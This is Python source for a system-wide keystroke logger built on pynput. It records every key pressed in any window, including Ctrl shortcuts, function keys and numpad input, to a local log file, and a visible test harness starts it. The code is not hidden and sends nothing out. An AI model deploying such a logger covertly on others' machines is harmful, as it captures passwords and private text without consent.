import re
import time
from pathlib import Path
from pynput.keyboard import Key, KeyCode, Listener

_active_listener: Listener | None = None
_active_log_path: Path | None = None

_NUMPAD_OP_MAP = {
    106: "*",
    107: "+",
    108: ",",
    109: "-",
    110: ".",
    111: "/",
}
_VK_TOKEN_RE = re.compile(r"^<(\d+)>$")


def _vk_to_char(vk: int | None, char: str | None) -> str | None:
    """Map KeyCode virtual-key numpad codes to printable characters."""
    if char:
        return char
    if vk is None:
        return None
    if 96 <= vk <= 105:
        return str(vk - 96)
    return _NUMPAD_OP_MAP.get(vk)


def start_keypen_listener(log_path: Path | str = "log.txt") -> Listener:
    """Start a pynput keyboard listener that appends keystrokes to log_path."""
    global _active_listener, _active_log_path

    target = Path(log_path)
    resolved_target = target.resolve()
    if _active_listener is not None and getattr(_active_listener, "running", False):
        if _active_log_path == resolved_target:
            return _active_listener
        stop_fn = getattr(_active_listener, "stop", None)
        if callable(stop_fn):
            stop_fn()
        _active_listener = None
        _active_log_path = None

    target.parent.mkdir(parents=True, exist_ok=True)
    target.touch(exist_ok=True)  # exists immediately at startup

    held_ctrls: set = set()  # tracks held Ctrl keys idempotently (Ctrl_L / Ctrl_R)
    last_printable: str | None = None
    last_printable_time = 0.0

    # Windows reports Ctrl+C/V/X as ASCII control chars; Linux/macOS report the letter.
    CTRL_CHAR_MAP = {
        "\x03": "C",
        "\x16": "V",
        "\x18": "X",
    }

    def _append(text: str, is_special: bool = False) -> None:
        with target.open("a", encoding="utf-8") as f:
            if is_special:
                f.write(f" {text} ")
            else:
                f.write(text)

    def _append_printable(text: str) -> None:
        nonlocal last_printable, last_printable_time
        now = time.monotonic()
        if text == last_printable and (now - last_printable_time) < 0.025:
            return
        last_printable = text
        last_printable_time = now
        _append(text)

    def write_to_file(key):
        nonlocal last_printable

        if key in (Key.ctrl_l, Key.ctrl_r):
            held_ctrls.add(key)
            return

        if held_ctrls and isinstance(key, KeyCode):
            char = key.char or ""
            if char in CTRL_CHAR_MAP:
                last_printable = None
                _append(f"[cntrl+{CTRL_CHAR_MAP[char]}]", is_special=True)
                return
            if char.lower() in ("c", "v", "x"):
                last_printable = None
                _append(f"[cntrl+{char.upper()}]", is_special=True)
                return
            if char and ord(char) < 32:
                return
            # Stale Ctrl recovery: clear stuck Ctrl state and fall through to log normally
            held_ctrls.clear()

        if isinstance(key, KeyCode) and not key.char:
            mapped = _vk_to_char(getattr(key, "vk", None), key.char)
            if mapped is not None:
                _append_printable(mapped)
                return

        letter = str(key).replace("'", "")

        vk_match = _VK_TOKEN_RE.match(letter)
        if vk_match:
            mapped = _vk_to_char(int(vk_match.group(1)), None)
            if mapped is not None:
                _append_printable(mapped)
                return

        # Function keys F1-F12 -> [fn+F1] ... [fn+F12]
        if letter.startswith("Key.f") and letter[5:].isdigit():
            n = int(letter[5:])
            if 1 <= n <= 12:
                last_printable = None
                _append(f"[fn+F{n}]", is_special=True)
                return

        if letter == "Key.space":
            last_printable = None
            _append(" ")
            return
        if letter == "Key.backspace":
            last_printable = None
            _append("[BACKSPACE]", is_special=True)
            return
        if letter == "Key.enter":
            last_printable = None
            _append("\n")
            return
        if letter in (
            "Key.shift",
            "Key.shift_l",
            "Key.shift_r",
            "Key.caps_lock",
        ):
            return

        # Other special Key.* names -> spaced bracket token (no repeat guard)
        if letter.startswith("Key."):
            last_printable = None
            _append(f"[{letter[4:].upper()}]", is_special=True)
            return

        _append_printable(letter)

    def on_release(key):
        if key in (Key.ctrl_l, Key.ctrl_r):
            held_ctrls.discard(key)

    listener = Listener(on_press=write_to_file, on_release=on_release)
    listener.start()
    _active_listener = listener
    _active_log_path = resolved_target
    return listener


if __name__ == "__main__":
    import sys

    log_path = Path(sys.argv[1]) if len(sys.argv) > 1 else Path("log.txt")
    print(f"Logging to: {log_path.resolve()}")
    print("Type in ANOTHER window to test Ctrl+C and F1-F12. Ctrl+C here stops.\n")

    _listener = start_keypen_listener(log_path)
    try:
        _listener.join()
    except KeyboardInterrupt:
        _listener.stop()
        print("Stopped.")